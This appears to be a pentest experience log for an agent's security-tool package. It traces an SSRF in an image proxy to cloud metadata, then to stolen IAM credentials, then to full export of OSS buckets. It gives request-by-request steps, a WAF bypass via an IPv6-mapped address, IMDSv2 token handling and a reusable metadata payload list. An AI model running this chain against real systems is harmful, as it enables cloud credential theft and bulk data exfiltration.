# [2026-02] SSRF → Cloud Metadata → AK/SK → Full OSS Data

## Scenario category
Web penetration testing / cloud security

## Objective overview
Use an SSRF vulnerability in a web application to access the cloud metadata service, obtain temporary credentials, and finally export all data from OSS buckets.

## Full execution chain

1. Discover that the image proxy endpoint is vulnerable to SSRF
   ```
   GET /api/proxy?url=http://127.0.0.1:8080 → 200 OK (internal port probing succeeded)
   ```
2. Attempt to access the cloud metadata
   ```
   GET /api/proxy?url=http://169.254.169.254/latest/meta-data/
   → returns the metadata directory listing
   ```
3. Obtain the IAM role name
   ```
   GET /api/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
   → ECS-Role-WebApp
   ```
4. Obtain temporary credentials
   ```
   GET /api/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ECS-Role-WebApp
   → AccessKeyId, SecretAccessKey, Token
   ```
5. Enumerate OSS buckets with the credentials
   ```bash
   export AWS_ACCESS_KEY_ID=AKIA...
   export AWS_SECRET_ACCESS_KEY=...
   export AWS_SESSION_TOKEN=...
   aws s3 ls  # or aliyun oss ls
   ```
6. Find sensitive buckets and export the data
   ```bash
   aws s3 sync s3://company-backup ./backup/
   ```

## Pitfalls encountered

| Problem | Cause | Solution | Time spent |
|------|------|---------|------|
| SSRF blocked 169.254 by a WAF | IP blacklist | bypass with the IPv6 address `[::ffff:169.254.169.254]` | 15min |
| Temporary credentials expire after 1 hour | STS Token has a short lifetime | write a script to refresh the Token automatically | 10min |
| Metadata v2 requires a Token | IMDSv2 protection | PUT first to get a Token, then request with the Token | 20min |

## Toolchain findings
- Alibaba Cloud and AWS use different metadata paths; you need to try both
- IMDSv2 requires two requests (PUT to get the token → GET with the token)
- Some cloud providers enable IMDSv2 by default, which makes SSRF harder

## Key code/commands

```bash
# IMDSv2 bypass (requires SSRF support for a custom Method and Header)
# Step 1: get the Token
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600

# Step 2: request with the Token
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
X-aws-ec2-metadata-token: <token>
```

## Reusable patterns/script snippets

```bash
# Quick SSRF cloud metadata detection payload list
PAYLOADS=(
  "http://169.254.169.254/latest/meta-data/"
  "http://169.254.169.254/metadata/v1/"
  "http://100.100.100.200/latest/meta-data/"
  "http://metadata.google.internal/computeMetadata/v1/"
)
```

## Improvement suggestions for this package
- routing.md already has the SSRF/cloud security routing ✓
- Recommend adding a comparison table of metadata paths for each cloud provider to pentest-tools/references

## Evolution actions
- [ ] Add the cloud metadata path comparison table to references

## Environment info
- Target: Alibaba Cloud ECS + OSS
- Web framework: Spring Boot 2.7
- SSRF type: full-response SSRF (Full SSRF)
